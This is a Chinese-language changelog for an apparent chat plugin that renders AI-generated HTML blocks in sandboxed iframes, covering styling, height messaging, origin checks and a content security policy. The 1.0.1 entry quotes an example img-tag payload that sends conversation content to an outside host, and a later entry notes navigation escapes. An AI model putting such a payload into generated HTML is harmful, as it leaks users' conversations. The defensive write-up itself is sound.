# 更新记录

## 1.1.0 — 2026-12-05

这一版只做一件事：让模型少花力气、少出错。三块改动，都朝「省 token」和「稳」这两个方向使劲。

- **内置样式词汇表 `dsh-ui/1`**：12 个类名 + 7 个主题变量，写在 `client.js` 的 `UI_CSS` 里当默认样式。以前每张卡片都得手写内联样式，一张仪表盘光样式就吃掉大半 token；现在 `<div class="dsh-card">` 就够。深浅色自动切，不用写两套。
  类名分三组：布局 `dsh-grid` `dsh-row` `dsh-stack` `dsh-card`；展示 `dsh-metric` `dsh-muted` `dsh-progress` `dsh-badge` `dsh-table`；交互 `dsh-button` `dsh-input` `dsh-control`。
  样式表里没有一处 URL、`@import`、`<link>`，也不引外部字体 —— 跟「自包含」这条底线不冲突。
- **高度上报更稳**：iframe 里原来 load、ResizeObserver、两个延时各报一次，内容一抖就连续 postMessage。现在差值 <2px 不报，多次触发用 `requestAnimationFrame` 合并。那个判断函数 `shouldUpdateHeight` 的源码直接 `toString()` 拼进 iframe 脚本 —— 一处实现两处用，不在框里抄第二份。**所以它必须保持纯函数**，不引用外部变量，以后改的时候留意。
- **去掉废弃的 `scrolling` 属性**：高度本来就等于内容高度，正常不出滚动条；撑到 900px 上限后由内嵌文档自己滚。改用滚动条样式美化，比那个各家行为不一致的属性可靠。

**测试 22 → 33 条**。新增的 11 条盯两件事：样式词汇表（12 个类名一个不缺、每个都真有声明块、7 个变量都在 `:root`、深色块重设变量、样式排在内容之前）与高度上报（第一次必报、差值小不报、差值大报、`NaN` 不算数、产物含 rAF）。

写测试时自己踩了两个**假绿**，都修了：`indexOf` 两边都返回 -1 时 `-1 < 正数` 恒真，得先断言存在；写死带空格的 `'prefers-color-scheme: dark'` 而实现里没空格，得用正则。

**仍然没验的**：真浏览器里样式观感是否如预期（测试只断言了产物文本）、交互回传（工单里排在 2.0.0，这一版没碰）。

## 1.0.2 — 2026-12-05

这一版不加功能，只做两件事：把话说准，把该测的测住。

改动来源是一份外部评审。它抓到我们三处说错或没想到的地方，都认了。

- **插件的失败一律退回代码块**：新增 `decideRender()` 与 `safeBuildDocument()`。流式中、空内容、非字符串输入、文档构建抛错，全部收敛到「显示原始代码块」这一个出口。插件出毛病可以，把整条消息搞没不行。
- **高度消息收紧**：抽出 `readHeightMessage()`，四道筛子 —— 要有自家 iframe 的 window 可比、`event.source` 必须匹配、类型要对、高度必须是有限正数。**字符串不再接受**（我们自己的脚本只发数字，放开字符串等于给畸形消息多开一个入口）。
- **高度上报的收件人改精确**：`postMessage` 的第二个参数是**收消息那一方**的源，指宿主页面，不是 iframe 自己 —— 1.0.1 那句注释把这个搞反了。新增 `documentTargetOrigin()`：宿主有正常源就精确发，只有拿到 `"null"`、空串或 `file://` 这类不透明源才退回 `'*'`，退回时在注释里认账。
- **CSP 的承诺降级**：1.0.1 写「外部请求全堵了」说过头了。`default-src 'none'` 管的是资源加载类请求，**不自动管页面导航** —— 沙箱里写 `location.href = 'https://…'` 仍可能跳走。现在只敢说「限制了资源加载和常见网络通信」，导航这条记进待办，没解决。
- **补测试**：`tests/fence-pure.test.mjs` 共 22 条，三个接缝 —— 渲染降级、消息接收校验、样式注入结果。`client.js` 的纯逻辑集中在一个注释划出的区块里，测试把那段文本抽出来在 Node 里执行，所以测的是真源码不是复制品。
- 加了 `scripts.test`（`node --test --test-isolation=none tests/*.test.mjs`）。此前这个包一个测试都没有。

**仍然没验的**：真浏览器里的交互、iframe 导航是否真被拦、Electron 子框架的权限设置。这些记在工单的 `Further Notes` 里，别当已经解决。

## 1.0.1 — 2026-12-05

补两条，都是照着开源方案调研出来的缺口。

- **加内容安全策略**：iframe 文档头写死 `default-src 'none'`，只放开内联脚本、内联样式、内联图片三类。
  在 1.0.0 里，AI 生成的 HTML 只要写个 `<img src="https://somewhere/?leak=会话内容">`，就能把内容发出去 —— 这条把外部请求全堵了。
- **超高可以滚了**：原来 `MAX_HEIGHT = 900` 且 `scrolling="no"`，内容超过 900px 的部分直接被裁掉、还滚不动。现在撑到上限时切成 `scrolling="auto"`。
- 给 `order: 0` 补了注释：0 是最外层，故意不看 `children`，不是 bug。

## 1.0.0 — 2026-12-05

第一版。

- 注册 `conversation.chat.markdown.fence` 的 `html` 层，把 ```html 代码块渲染成沙箱 iframe。
- 沙箱只给 `allow-scripts`，不给 `allow-same-origin`。
- 高度由 iframe 内部 `postMessage` 上报，父页校验 `event.source` 后取用，钳在 80–900px。
- 流式输出期间保留原始代码块，避免 iframe 反复重建闪烁。
- 跟随系统深浅色（`prefers-color-scheme`）。
- Host 半身是空的：所有逻辑都在浏览器里。
